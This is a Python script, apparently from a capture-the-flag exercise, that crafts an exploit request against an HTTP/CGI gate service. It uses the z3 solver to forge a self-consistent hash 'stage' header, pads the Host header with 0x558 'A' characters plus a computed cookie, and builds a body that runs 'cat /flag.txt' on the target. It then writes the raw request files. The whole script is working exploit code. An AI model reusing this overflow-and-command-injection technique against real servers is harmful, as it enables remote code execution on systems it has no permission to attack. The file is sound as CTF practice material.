#!/usr/bin/env /Users/jeromequeck/CTF/.venv/bin/python
import json
import sys
from pathlib import Path

import z3

HERE = Path(__file__).resolve().parent
sys.path.insert(0, str(HERE))
import craft_full_gate_body as c


OUT = HERE / "http_gate03"
MASK = (1 << 64) - 1


def bv64(x):
    return z3.BitVecVal(x & MASK, 64)


def rol(x, r):
    return z3.RotateLeft(x, r)


def mix64(x):
    x = x ^ z3.LShR(x, 30)
    x = x * bv64(0xBF58476D1CE4E5B9)
    x = x ^ z3.LShR(x, 27)
    x = x * bv64(0x94D049BB133111EB)
    x = x ^ z3.LShR(x, 31)
    return x


def fnv_update(h, b):
    return (h ^ z3.ZeroExt(24, b)) * z3.BitVecVal(0x1000193, 32)


def marker_cookie_sym(h0c, h10, tag32):
    tag64 = z3.ZeroExt(32, tag32)
    x = (z3.BitVecVal(h10, 64) << 9) ^ (tag64 << 21) ^ z3.BitVecVal(h0c, 64) ^ bv64(0x434F555249455237)
    x = x * bv64(0x9E3779B97F4A7C15)
    low = z3.Extract(3, 0, tag32)
    out = None
    for n in range(16):
        val = rol(x, n + 7) ^ bv64(0xA24BAED4963EE407)
        out = val if out is None else z3.If(low == n, val, out)
    return out


def solve_stage(prefix: bytes, suffix: bytes, path_info: bytes, content_length: int, h0c: int, h10: int, seed: int, host_cookie: int):
    nibbles = [z3.BitVec(f"n{i}", 4) for i in range(16)]
    bytes16 = []
    for n in nibbles:
        b = z3.If(z3.ULT(n, 10), z3.ZeroExt(4, n) + 0x30, z3.ZeroExt(4, n) + 0x57)
        bytes16.append(z3.Extract(7, 0, b))

    h = z3.BitVecVal(0x811C9DC5, 32)
    for ch in prefix:
        h = fnv_update(h, z3.BitVecVal(ch, 8))
    for b in bytes16:
        h = fnv_update(h, b)
    for ch in suffix:
        h = fnv_update(h, z3.BitVecVal(ch, 8))
    tag = h
    tag64 = z3.ZeroExt(32, tag)
    marker = marker_cookie_sym(h0c, h10, tag)
    jmp = mix64((tag64 << 11) ^ (z3.BitVecVal(h10, 64) << 47) ^ bv64(seed) ^ bv64(0x6A73696D705F6275))
    body80 = jmp ^ bv64(0x9C8E949AA062989E)
    body88 = jmp ^ bv64(0x01A00000)
    body90 = rol(bv64(seed & 0xFFFFFFFF) ^ z3.ZeroExt(32, z3.Extract(31, 0, marker)), 17) ^ jmp
    stack = mix64(
        rol(body80, 7)
        ^ bv64(content_length)
        ^ (bv64(c.tag32(path_info)) << 29)
        ^ rol(body88, 19)
        ^ rol(body90, 31)
        ^ bv64((0xF8 * 0x9E3779B97F4A7C15) & MASK)
        ^ bv64((int.from_bytes(b"GILA_TER", "little") + int.from_bytes(b"1_METSYS", "little")) & MASK)
        ^ bv64(host_cookie)
        ^ (tag64 << 17)
        ^ bv64(0x737461636B5F7373)
    )

    solver = z3.Solver()
    for i, n in enumerate(nibbles):
        solver.add(n == z3.Extract(63 - 4 * i, 60 - 4 * i, stack))
    if solver.check() != z3.sat:
        raise RuntimeError("no fixed point for CGI_STACK_STAGE")
    model = solver.model()
    return "".join("0123456789abcdef"[model.eval(n).as_long()] for n in nibbles)


def build():
    OUT.mkdir(parents=True, exist_ok=True)
    path_info = b"/YcGmCHk-vy"
    content_length = 0x240
    h0c = 0x11
    h10 = 29
    seed = c.mix64((h0c << 44) ^ (h10 << 19) ^ 0x484570243E202F2C)
    host_cookie = ((content_length << 7) ^ seed ^ 0x5353495F504F5354) & 0xFFFFFFFFFFFF
    host = ("A" * 0x558) + f"{host_cookie:012x}:7000"

    prefix = (
        f"POST {path_info.decode()} HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        "User-Agent: codex-http-gate03\r\n"
        "Connection: close\r\n"
        f"Content-Length: {content_length}\r\n"
        "CGI_STACK_STAGE: "
    ).encode("latin1")
    suffix = (
        "\r\n"
        "-tveemh: LSYMm.\r\n"
        + "".join("l: x\r\n" for _ in range(30))
        + "\r\n"
    ).encode("latin1")
    stage = solve_stage(prefix, suffix, path_info, content_length, h0c, h10, seed, host_cookie)
    head = prefix + stage.encode() + suffix
    body, env, summary = c.build(b"cat /flag.txt", content_length, path_info=path_info, courier_head=head)
    request = head + body
    (OUT / "head.bin").write_bytes(head)
    (OUT / "body.bin").write_bytes(body)
    (OUT / "request.bin").write_bytes(request)
    meta = {
        "path": path_info.decode(),
        "host": host,
        "stage": stage,
        "content_length": content_length,
        "head_tag32": f"{c.tag32(head):08x}",
        "request_len": len(request),
        **summary,
    }
    (OUT / "meta.json").write_text(json.dumps(meta, indent=2) + "\n")
    print(json.dumps(meta, indent=2))


def main():
    build()
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
